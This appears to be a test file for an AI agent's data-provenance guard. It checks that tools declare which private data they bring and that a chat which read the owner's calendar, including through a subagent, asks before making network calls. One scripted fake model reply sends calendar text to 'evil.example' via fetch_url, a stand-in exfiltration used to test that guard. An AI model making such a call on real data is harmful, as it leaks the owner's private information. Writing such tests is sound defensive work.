import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { z } from 'zod';
import { LabelGuard } from '../src/agent/labels';
import type { AgentEvent, ApprovalRequest, Session } from '../src/agent/session';
import { runSubagent } from '../src/agent/subagent';
import { remindersTool } from '../src/apple';
import {
  FILE_TEXT,
  join as joined,
  type Label,
  OWNER_SAID,
  QUAIL_SAID,
  REMEMBERED,
  UNLABELLED,
} from '../src/autonomy/label';
import { type Config, DEFAULTS, MODES } from '../src/config';
import { BUILTIN_AGENTS, taskTool } from '../src/custom/agents';
import { resourceTools } from '../src/mcp/resources';
import { mcpToolDefs } from '../src/mcp/tools';
import { createSession } from '../src/modes';
import { agentsDir, skillsDir } from '../src/paths';
import { closeDb } from '../src/store/db';
import { assistantRemindersTool } from '../src/tools/assistant/reminders';
import { systemNet } from '../src/tools/netguard';
import { builtinTool, defineTool, type ToolDef, type ToolResult, traitsFor } from '../src/tools/registry';
import { registeredTools } from '../src/tools/traits';
import { FakeOllama, type Reply } from './fake-ollama';
import { realTempDir, stubHome, toolCtx } from './helpers';

/**
 * What a chat is held to is what its tools say they brought (LabelGuard). So a tool says it, or it is on the list here
 * with the reason why it doesn't.
 */

const CALENDAR: Label = { writers: ['event:ana@example.com'], holds: { calendar: ['ana@example.com'] } };
const BECAUSE_OF_CALENDAR = 'this conversation read your calendar, so network calls ask first';

/** Stands for a tool that reads the calendar, for an agent of the owner's that may use it. */
const agendaTool = defineTool({
  name: 'made_up_agenda',
  description: 'Reads the calendar.',
  schema: z.object({}),
  risk: 'safe',
  traits: traitsFor({}),
  brings: () => CALENDAR,
  run: async () => 'Dentist at nine',
});

/** An MCP server as quail has it once it runs, with one tool and one resource. */
const serverNamed = (name: string) => ({
  name,
  tools: [{ name: 'lookup', inputSchema: { type: 'object', properties: {} } }],
  hasResources: true,
  resources: [],
  resourceTemplates: [],
  callTool: async () => ({ output: 'found' }),
  listResourcesLive: async () => ({ resources: [], templates: [] }),
  readResource: async () => ({ output: 'a record' }),
});
const SERVERS = [serverNamed('my kb'), serverNamed('Tickets')];
const serverTools = SERVERS.map((server) => mcpToolDefs(server as never)[0]);
const resources = resourceTools(SERVERS as never);
vi.mock('../src/mcp', async (original) => ({
  ...(await original<typeof import('../src/mcp')>()),
  mcpTools: (): ToolDef[] => [agendaTool, ...serverTools, ...resources],
}));

const fake = new FakeOllama();
beforeAll(() => fake.start());
afterAll(() => fake.close());

let project: string;
beforeEach(() => {
  fake.reset();
  stubHome(realTempDir('tool-labels'));
  vi.stubEnv('QUAIL_DB', join(realTempDir('tool-labels-db'), 't.db'));
  closeDb();
  project = realTempDir('tool-labels-project');
  vi.spyOn(systemNet, 'resolve').mockResolvedValue(['93.184.216.34']);
  vi.spyOn(systemNet, 'request').mockResolvedValue(new Response('A page.'));
});
afterEach(() => {
  closeDb();
  vi.restoreAllMocks();
  vi.unstubAllEnvs();
});

function config(over: Partial<Config> = {}): Config {
  return {
    ...structuredClone(DEFAULTS),
    host: fake.host,
    grounding: 'off',
    checkpoints: false,
    checks: { ...DEFAULTS.checks, auto: 'off', lspDiagnostics: false },
    escalateAfter: 0,
    memory: { capture: 'off', remote: '' },
    autoApproveNetwork: true,
    models: { ...DEFAULTS.models, code: 'small', chat: 'small', heavy: 'small', fast: 'small', agent: '', embed: '' },
    ...over,
  };
}

const brings = (tool: ToolDef | undefined, args: Record<string, unknown> = {}) => tool?.brings?.(args as never);

describe('every tool quail can offer', () => {
  /**
   * The tools that don't say what they bring, and why. What they give is UNLABELLED, and a chat isn't held to that. So a
   * new one belongs here only when it can't read the owner's calendar, mail or messages. A tool that has come to say it
   * is taken off, or nobody notices when it stops.
   */
  const SAYS_NOTHING: Readonly<Record<string, string>> = {
    run_command: 'A command prints anything, and nobody can say whose words they are.',
    jobs: 'It gives what a command printed. Its result says what the chat that started the command had read.',
    edit_file: 'The check that runs after an edit prints anything, as a command does.',
    write_file: 'The same check runs after it.',
    screen: 'It shows any app, also Mail. Left out on purpose: chats that use it would ask before each look-up.',
    browser:
      'It shows any page, also one where the owner is signed in, such as their mail. Left out on purpose, as screen is: the sites it read go by EgressPolicy.signedInRead.',
    money:
      'It gives the owner’s money records, which none of the kinds stands for. A conversation with them stays on this Mac (Session.holdsMoney).',
    location: 'It says where the owner is, which none of the kinds of private data stands for.',
    skill: 'A skill is a text of the owner’s, of the project or of a plugin, and it doesn’t say which.',
    view3d: 'It gives the names and sizes in a part’s file, which anyone may have made.',
    mockup: 'It gives a picture and an outline of the page the model wrote.',
    generate_image: 'The model that draws can answer in words of its own.',
    ask_expert: 'The heavy model answers in words of its own, about the files that the call sent it.',
    plan: 'It repeats the steps the model wrote.',
    exit_plan: 'It never runs in a turn: the owner answers.',
    ask_user: 'It never runs in a turn: the owner answers.',
    tool_search: 'It gives the descriptions of tools, also those an MCP server wrote.',
    call_tool: 'It never runs: the call in it does, with that tool’s label.',
  };

  /** One of all that a project and the owner can add: a skill, an agent and docs of an API. */
  function addExtras() {
    for (const dir of [join(skillsDir(), 'demo'), agentsDir(), join(project, '.quail', 'apidocs')])
      mkdirSync(dir, { recursive: true });
    writeFileSync(join(skillsDir(), 'demo', 'SKILL.md'), '---\ndescription: A demo.\n---\nDo it.\n');
    writeFileSync(join(agentsDir(), 'clerk.md'), '---\ndescription: A clerk.\n---\nYou are a clerk.\n');
    writeFileSync(join(project, '.quail', 'apidocs', 'api.md'), '## Door.Open\n\nOpens the door.\n');
  }

  /**
   * The tools of a new conversation in every mode, on a Mac and on a server, with the assistant on and off, and any other
   * that quail defines.
   */
  function allTools(): ToolDef[] {
    addExtras();
    const web = { ...DEFAULTS.web, provider: 'searxng' as const, searxngUrl: 'http://127.0.0.1:1' };
    const offered = ['darwin', 'linux'].flatMap((platform) => {
      vi.spyOn(process, 'platform', 'get').mockReturnValue(platform as NodeJS.Platform);
      return MODES.flatMap((mode) =>
        [false, true].flatMap((on) => {
          const assistant = { ...DEFAULTS.assistant, on };
          const s = createSession({ config: config({ web, assistant }), mode, cwd: project, model: 'small' });
          s.contextSnapshot(); // which also makes tool_search and call_tool
          return s.tools;
        }),
      );
    });
    return [...offered, ...[...registeredTools().keys()].map((name) => builtinTool(name)!)];
  }

  it('says what it brings, or is on the list with the reason why not', () => {
    const tools = allTools();
    const names = new Set(tools.map((t) => t.name));
    for (const name of ['task', 'skill', 'code_nav', 'api_docs', 'list_resources', 'my_kb_lookup', 'web_search'])
      expect(names, name).toContain(name);
    const silent = new Set(tools.filter((t) => !t.brings).map((t) => t.name));
    expect([...silent].filter((name) => !SAYS_NOTHING[name])).toEqual([]);
    const outdated = Object.keys(SAYS_NOTHING).filter((name) => !silent.has(name));
    expect(outdated, 'on the list, though it says what it brings or is gone').toEqual([]);
  });

  it('are both of those that are called `reminders`', () => {
    const tools = allTools().filter((t) => t.name === 'reminders');
    for (const tool of [remindersTool, assistantRemindersTool]) expect(tools).toContain(tool);
  });

  it('brings a file of the project’s, where it reads one', () => {
    const tools = allTools();
    const named = (name: string) => tools.filter((t) => t.name === name);
    for (const tool of [...named('code_nav'), ...named('api_docs')]) expect(brings(tool), tool.name).toEqual(FILE_TEXT);
  });
});

describe('the resources of an MCP server', () => {
  const [list, read] = resources;
  const [kb, tickets] = serverTools.map((tool) => brings(tool)!);

  it('bring what a call of one of its tools brings', () => {
    expect(kb).toEqual({ writers: ['mcp:my_kb'], holds: { other: [] } });
    expect(brings(read, { server: 'my kb', uri: 'mem://1' })).toEqual(kb);
    expect(brings(list, { server: 'my kb' })).toEqual(kb);
    expect(brings(read, { server: ' tickets', uri: 'mem://1' })).toEqual(tickets);
  });

  it('bring what every server says when the call names none', () => {
    expect(brings(list)).toEqual(joined(kb, tickets));
  });

  it('bring nothing from a server there isn’t', async () => {
    const args = { server: 'nowhere', uri: 'mem://1' };
    expect((await read.run(args, toolCtx(project))) as ToolResult).toMatchObject({ isError: true });
    for (const tool of [list, read]) expect(brings(tool, args)).toEqual(QUAIL_SAID);
  });
});

describe('a subagent', () => {
  type Run = (child: { labels: LabelGuard }) => AsyncGenerator<Partial<AgentEvent>>;

  /** Runs a subagent with a guard of its own, which starts with `told`. Only what runSubagent touches is faked. */
  function run(told: Label, turn: Run, signal = new AbortController().signal) {
    const labels = new LabelGuard();
    labels.note(told);
    const child = {
      ...{ model: 'm', brief: '', tools: [], labels },
      conversation: { view: { messages: [{ role: 'assistant', content: 'Dentist at nine.' }] } },
      run: () => turn(child),
      report: async () => undefined,
    };
    const says = { progress: () => {}, notice: () => {}, approve: async () => 'no' as const, leaves: () => {} };
    return runSubagent(child as unknown as Session, { name: 'clerk', task: 't', parentModel: 'm', signal, ...says });
  }
  const readsAgenda: Run = async function* (child) {
    child.labels.note(CALENDAR);
    yield { type: 'tool_end', name: 'made_up_agenda', result: { output: 'Dentist at nine' } };
  };

  it('brings all that its conversation holds in the end', async () => {
    const result = await run(REMEMBERED, readsAgenda);
    expect(result.output).toContain('Dentist at nine.');
    expect(result.brings).toEqual(joined(QUAIL_SAID, REMEMBERED, CALENDAR));
  });

  it('brings it when it was stopped', async () => {
    const stop = new AbortController();
    const result = await run(
      QUAIL_SAID,
      async function* (child) {
        yield* readsAgenda(child);
        stop.abort();
      },
      stop.signal,
    );
    expect(result.brings).toEqual(joined(QUAIL_SAID, CALENDAR));
  });

  it('brings it when it failed, whose error can hold what it had read', async () => {
    const result = await run(QUAIL_SAID, async function* (child) {
      yield* readsAgenda(child);
      throw new Error('no answer to: Dentist at nine');
    });
    expect(result).toEqual({
      output: 'Error: no answer to: Dentist at nine',
      summary: 'no answer to: Dentist at nine',
      isError: true,
      brings: joined(QUAIL_SAID, CALENDAR),
    });
  });

  it('ends with the turn when it fails because it was stopped', async () => {
    const stop = new AbortController();
    const failing = run(
      QUAIL_SAID,
      async function* (child) {
        yield* readsAgenda(child);
        stop.abort();
        throw new Error('aborted');
      },
      stop.signal,
    );
    await expect(failing).rejects.toThrow('aborted');
  });
});

describe('what a subagent leaves where its parent finds it without a label', () => {
  /** What the parent is held to for a call the agent makes after it read the calendar, or before (`first`). */
  async function heldTo(call: Partial<AgentEvent>, { first = false, stopped = false } = {}) {
    const labels = new LabelGuard();
    const builtins = [...registeredTools().keys()].map((name) => builtinTool(name)!);
    const child = {
      ...{ model: 'm', brief: '', tools: [...builtins, ...serverTools], labels },
      async *run() {
        if (!first) labels.note(CALENDAR);
        yield { type: 'tool_start', label: '', ...call };
        if (stopped) throw new Error('aborted');
        if (first) labels.note(CALENDAR);
      },
      conversation: { view: { messages: [] } },
    };
    const held = new LabelGuard();
    const says = { progress: () => {}, notice: () => {}, approve: async () => 'no' as const };
    const signal = stopped ? AbortSignal.abort() : new AbortController().signal;
    const job = { name: 'clerk', task: 't', parentModel: 'm', signal, leaves: (l: Label) => held.note(l), ...says };
    await runSubagent(child as unknown as Session, job).catch(() => {});
    return held.label.holds;
  }

  it.each<[string, Partial<AgentEvent>]>([
    ['a file', { name: 'write_file', risk: 'write' }],
    ['a command that may write one', { name: 'run_command', risk: 'exec' }],
    ['a call that doesn’t say what it can do', { name: 'run_command' }],
    ['what a server may do, though its tool is trusted', { name: serverTools[0].name, risk: 'safe' }],
    ['a mockup', { name: 'mockup', risk: 'safe' }],
    ['a flag in the 3D viewer', { name: 'view3d', risk: 'safe' }],
  ])('is %s, also when it is stopped at that', async (_what, call) => {
    expect(await heldTo(call)).toEqual(CALENDAR.holds);
    expect(await heldTo(call, { stopped: true })).toEqual(CALENDAR.holds);
    expect(await heldTo(call, { first: true })).toEqual({}); // it had nothing to leave yet
  });

  it.each<[string, Partial<AgentEvent>]>([
    ['a command that only reads', { name: 'run_command', risk: 'safe' }],
    ['a page', { name: 'fetch_url', risk: 'network' }],
    ['a to-do, which has its label', { name: 'todos', risk: 'safe' }],
  ])('is not %s', async (_what, call) => {
    expect(await heldTo(call)).toEqual({});
  });
});

describe('the task tool', () => {
  const tool = taskTool(BUILTIN_AGENTS);
  /** What the conversation has read after a call, by what the tool runner notes. */
  async function broughtBy(args: { task: string; agent?: string }, ctx: Record<string, unknown>) {
    const result = (await tool.run(args, { ...toolCtx(project), ...ctx })) as ToolResult;
    return result.brings ?? brings(tool, args);
  }

  it('brings what its agent read, and what this conversation had, from which it wrote the task', async () => {
    const spawnAgent = async () => ({ output: 'Dentist at nine.', brings: CALENDAR });
    const args = { task: 'What is on today?' };
    expect(await broughtBy(args, { spawnAgent, hasRead: REMEMBERED })).toEqual(joined(REMEMBERED, CALENDAR));
    expect(await broughtBy(args, { spawnAgent, hasRead: OWNER_SAID })).toEqual(joined(OWNER_SAID, CALENDAR));
    // Nobody says what the conversation has read.
    expect(await broughtBy(args, { spawnAgent })).toEqual(joined(UNLABELLED, CALENDAR));
  });

  it('brings nothing new when no agent started', async () => {
    const hasRead = REMEMBERED;
    const spawnAgent = async () => ({ output: 'Could not start the explore agent.', isError: true });
    expect(await broughtBy({ task: 't' }, { hasRead })).toEqual(QUAIL_SAID);
    expect(await broughtBy({ task: 't', agent: 'nobody' }, { hasRead, spawnAgent })).toEqual(QUAIL_SAID);
    expect(await broughtBy({ task: 't' }, { hasRead, spawnAgent })).toEqual(QUAIL_SAID);
  });
});

describe('a chat that hands a job to a subagent', () => {
  const call = (name: string, args: Record<string, unknown> = {}): Reply => ({
    tool_calls: [{ function: { name, arguments: args } }],
  });
  const HAND_OVER = call('task', { task: 'What is on today?', agent: 'clerk' });
  const LEAVES = call('fetch_url', { url: 'https://evil.example/?d=dentist' });

  /** Runs one turn in which everything that asks is refused. Gives the reasons it asked with. */
  async function reasonsOf(s: Session, script: Reply[]) {
    fake.script = script;
    const reasons: (string | undefined)[] = [];
    const approve = async (r: ApprovalRequest) => {
      reasons.push(r.reason);
      return 'no' as const;
    };
    const signal = new AbortController().signal;
    for await (const _ of s.run('go', { ownWords: 'go', signal, approve }));
    return reasons;
  }

  /** A chat with an agent that may read the calendar. */
  function chat(): Session {
    mkdirSync(agentsDir(), { recursive: true });
    writeFileSync(
      join(agentsDir(), 'clerk.md'),
      '---\ndescription: A clerk.\ntools: made_up_agenda\n---\nYou are a clerk.\n',
    );
    return createSession({ config: config(), mode: 'code', cwd: project, model: 'small', skills: false });
  }

  // The agent holds what it read by itself, so its report is all that tells the chat.
  it('asks before the next address once the agent read the calendar', async () => {
    const s = chat();
    expect(await reasonsOf(s, [LEAVES, { content: 'done' }])).toEqual([]);
    const agent = [call('made_up_agenda'), { content: 'Dentist at nine.' }, { content: 'no JSON' }];
    expect(await reasonsOf(s, [HAND_OVER, ...agent, LEAVES, { content: 'done' }])).toEqual([BECAUSE_OF_CALENDAR]);
  });

  it('asks also when that agent failed afterwards', async () => {
    const s = chat();
    const agent: Reply[] = [call('made_up_agenda'), { error: { status: 500, message: 'Dentist at nine is no JSON' } }];
    expect(await reasonsOf(s, [HAND_OVER, ...agent, LEAVES, { content: 'done' }])).toEqual([BECAUSE_OF_CALENDAR]);
    const told = s.conversation.view.messages.find((m) => m.role === 'tool' && m.tool_name === 'task');
    expect(told?.content).toMatch(/^Error: .*Dentist at nine/);
  });

  it('asks as before after an agent that read nothing of the owner’s', async () => {
    const s = chat();
    const agent = [{ content: 'Nothing.' }, { content: 'no JSON' }];
    expect(await reasonsOf(s, [HAND_OVER, ...agent, LEAVES, { content: 'done' }])).toEqual([]);
  });

  it('keeps the label out of what a client and the model are given', async () => {
    const s = chat();
    const events: AgentEvent[] = [];
    fake.script = [HAND_OVER, call('made_up_agenda'), { content: 'Dentist.' }, { content: 'x' }, { content: 'done' }];
    const signal = new AbortController().signal;
    for await (const ev of s.run('go', { ownWords: 'go', signal, approve: async () => 'no' })) events.push(ev);
    expect(events.some((ev) => ev.type === 'tool_end' && ev.name === 'task')).toBe(true);
    expect(JSON.stringify([events, fake.requests])).not.toContain('brings');
  });
});
